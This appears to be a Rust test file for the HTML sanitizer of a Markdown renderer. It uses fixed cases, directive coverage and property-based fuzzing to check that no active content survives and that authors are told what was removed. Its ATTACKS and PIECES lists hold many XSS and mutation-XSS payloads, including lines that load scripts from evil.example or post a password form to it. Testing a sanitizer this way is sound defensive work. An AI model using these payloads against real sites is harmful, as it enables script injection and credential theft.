//! Read back with an HTML parser: what a browser would build from the page is what must be safe.

use std::sync::LazyLock;

use proptest::prelude::*;
use scraper::{Html, Selector};

use super::*;
use crate::{MarkdownRenderer, NoLinkTargets, Rendered, Renderer, catalogue};

static RENDERER: LazyLock<MarkdownRenderer> = LazyLock::new(MarkdownRenderer::new);

fn render(markdown: &str) -> Rendered {
    RENDERER.render(markdown, &NoLinkTargets)
}

/// What in `html` could run, open another document or send something, by a judge that shares no code with the pass.
fn active_parts(html: &str) -> Vec<String> {
    let page = Html::parse_document(html);
    let all = Selector::parse("body *, head *").expect("a selector");
    let mut found = Vec::new();
    for element in page.select(&all) {
        let name = element.value().name();
        if [
            "script",
            "iframe",
            "frame",
            "object",
            "embed",
            "applet",
            "form",
            "base",
            "meta",
            "link",
            "template",
            "noscript",
            "textarea",
            "foreignObject",
            "math",
            "portal",
        ]
        .contains(&name)
        {
            found.push(format!("<{name}>"));
        }
        if name == "style" {
            let rules = element.text().collect::<String>().to_lowercase();
            if ["@import", "http", "\\", "<"]
                .iter()
                .any(|bad| rules.contains(bad))
            {
                found.push(format!("<style>{rules}"));
            }
        }
        for (key, value) in element.value().attrs() {
            let value: String = value
                .chars()
                .filter(|c| !c.is_whitespace() && !c.is_control())
                .collect::<String>()
                .to_lowercase();
            let runs = ["javascript:", "vbscript:", "data:text", "data:application"]
                .iter()
                .any(|scheme| value.starts_with(scheme));
            let addressed = [
                "href",
                "xlink:href",
                "src",
                "srcset",
                "action",
                "to",
                "from",
                "values",
            ];
            if key.starts_with("on")
                || ["srcdoc", "formaction", "action", "ping"].contains(&key)
                || runs && addressed.contains(&key)
                || key == "attributeName" && (value.starts_with("on") || value.ends_with("href"))
                || key == "style" && (value.contains("url(http") || value.contains('\\'))
            {
                found.push(format!("{key}={value}"));
            }
        }
    }
    found
}

/// Known ways to smuggle a script past a cleaner, each with a word the author must be told, or none where Markdown already
/// reads it as text.
const ATTACKS: [(&str, &str); 27] = [
    ("<script>alert(1)</script>", "`<script>`"),
    ("Hi <SCRIPT SRC=//evil.example/a.js></SCRIPT>", "`<script>`"),
    ("<img src=x onerror=alert(1)>", "`onerror`"),
    ("<img/src=\"x\"/onerror=alert(1)>", ""),
    ("<b onclick='alert(1)'>q</b>", "`onclick`"),
    ("<body onload=alert(1)>", "`<body>`"),
    ("<details open ontoggle=alert(1)>x</details>", "`ontoggle`"),
    ("[a](javascript:alert(1))", "`href="),
    ("[a](JaVaScRiPt&colon;alert(1))", "`href="),
    ("<a href=\"java&Tab;script:alert(1)\">x</a>", "`href="),
    ("<a href=\"\u{1}javascript:alert(1)\">x</a>", "`href="),
    ("<a href='&#x6A;avascript&colon;alert(1)'>x</a>", "`href="),
    (
        "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
        "`href=",
    ),
    (
        "<iframe src=\"https://evil.example\"></iframe>",
        "`<iframe>`",
    ),
    (
        "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>",
        "`<iframe>`",
    ),
    (
        "<form action=\"https://evil.example\"><input type=password name=p></form>",
        "`<form>`",
    ),
    ("<object data=\"/uploads/a.svg\"></object>", "`<object>`"),
    (
        "<meta http-equiv=refresh content=\"0;url=https://evil.example\">",
        "`<meta>`",
    ),
    ("<base href=\"https://evil.example/\">", "`<base>`"),
    (
        "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
        "`<math>`",
    ),
    (
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
        "`<noscript>`",
    ),
    (
        "<style>@import url(https://evil.example/a.css)</style>",
        "`<style>`",
    ),
    ("<style><!--</style><script>alert(1)</script>", "`<script>`"),
    (
        "<div style=\"background:u\\72l(https://evil.example/a)\">x</div>",
        "`style=",
    ),
    ("text <svg onload=\"alert(1)\"><g/></svg>", "`onload`"),
    (
        "<svg><animate attributeName=href values=\"javascript:alert(1)\"/></svg>",
        "`attributename=",
    ),
    (
        "<svg><title><b title=\"</title><img src=x onerror=alert(1)>\"></svg>",
        "",
    ),
];

#[test]
fn nothing_active_reaches_the_page_and_the_author_is_told() {
    for (attack, told) in ATTACKS {
        for markdown in [
            attack.to_owned(),
            format!("Before.\n\n{attack}\n\nAfter."),
            format!(":::callout \"Inside\"\n{attack}\n:::"),
            format!(":::details \"More\"\n:::aside x\n{attack}\n:::\n:::"),
            format!(":::mystery\n{attack}\n:::"),
            format!("| a |\n|---|\n| {attack} |"),
            format!("- item\n\n  {attack}"),
        ] {
            let page = render(&markdown);
            assert_eq!(
                active_parts(&page.html),
                Vec::<String>::new(),
                "{markdown}\n{}",
                page.html
            );
            assert!(
                page.diagnostics.iter().any(|d| d.message.contains(told)) || told.is_empty(),
                "silent about {markdown}: {:?}",
                page.diagnostics
            );
        }
    }
}

#[test]
fn every_field_of_every_block_is_covered() {
    for spec in catalogue::DIRECTIVES {
        let hostile = spec
            .example
            .replace("https://", "javascript:alert(1)//")
            .replace('|', "| <img src=x onerror=alert(1)> |");
        let page = render(&hostile);
        assert_eq!(
            active_parts(&page.html),
            Vec::<String>::new(),
            "{}\n{}",
            spec.name,
            page.html
        );
    }
}

#[test]
fn what_was_stopped_is_shown_as_text_with_its_line() {
    let page = render("One.\n\nTwo.\n\n<iframe src=\"https://example.com/demo\"></iframe>");
    assert!(
        page.html
            .contains("&lt;iframe src=\"https://example.com/demo\"&gt;&lt;/iframe&gt;"),
        "{}",
        page.html
    );
    assert_eq!(page.diagnostics.len(), 1, "{:?}", page.diagnostics);
    assert_eq!(page.diagnostics[0].line, 5);
}

#[test]
fn harmless_html_passes_as_it_was_written() {
    let kept = "<p>One<br>two <kbd>Ctrl</kbd> <mark class=\"x\">m</mark> <a href=\"https://example.com/?a=1&b=2\" target=\"_blank\" rel=\"noopener\">out</a> <a href=\"mailto:a@example.com\">mail</a> <a href=\"#top\">up</a> <img src=\"/uploads/a.png\" alt=\"a &gt; b\" width=\"4\" height=\"5\" /></p>";
    assert_eq!(make_safe(kept), (kept.to_owned(), Vec::new()));
    let video = "<video src=\"/uploads/a.mp4\" controls muted playsinline></video>";
    assert_eq!(make_safe(video), (video.to_owned(), Vec::new()));
}

/// `Vec<T>` outside a code span used to lose its `<T>`.
#[test]
fn a_type_parameter_in_prose_is_text() {
    let page = render("Use Vec<T> here.");
    assert!(page.html.contains("Vec&lt;T&gt; here."), "{}", page.html);
}

#[test]
fn a_tag_that_never_ends_swallows_nothing_and_opens_nothing() {
    let (html, _) = make_safe("<p>a</p><a href=\"x <b>c</b><script>");
    assert_eq!(html, "<p>a</p>&lt;a href=\"x &lt;b>c&lt;/b>&lt;script>");
}

proptest! {
    #[test]
    fn no_arrangement_of_markup_gets_something_active_through(
        pieces in prop::collection::vec(prop::sample::select(PIECES.to_vec()), 0..16),
    ) {
        let soup = pieces.concat();
        let (html, _) = make_safe(&soup);
        prop_assert_eq!(active_parts(&html), Vec::<String>::new(), "{}", html);
        // Scripts of the site read a part of the page and write it back, so the second reading must be safe too.
        let again = Html::parse_fragment(&html).root_element().inner_html();
        prop_assert_eq!(active_parts(&again), Vec::<String>::new(), "{}", again);
        prop_assert_eq!(&make_safe(&html).0, &html, "not settled after one pass");
    }
}

const PIECES: [&str; 40] = [
    "<p>",
    "</p>",
    "<svg>",
    "</svg>",
    "<title>",
    "</title>",
    "<desc>",
    "<style>",
    "</style>",
    "<math>",
    "<mtext>",
    "<table>",
    "<select>",
    "<textarea>",
    "</textarea>",
    "<noscript>",
    "</noscript>",
    "<template>",
    "<xmp>",
    "<plaintext>",
    "<!--",
    "-->",
    "--!>",
    "<![CDATA[",
    "]]>",
    "<img src=x onerror=alert(1)>",
    "<script>alert(1)</script>",
    "<a title=\"",
    "<a title='",
    "\"",
    "'",
    ">",
    "/>",
    "<a href=javascript:alert(1)>",
    "&lt;img src=x onerror=alert(1)&gt;",
    "<b data-x=`",
    "a{color:red}",
    "<",
    "</",
    " onclick=alert(1) ",
];
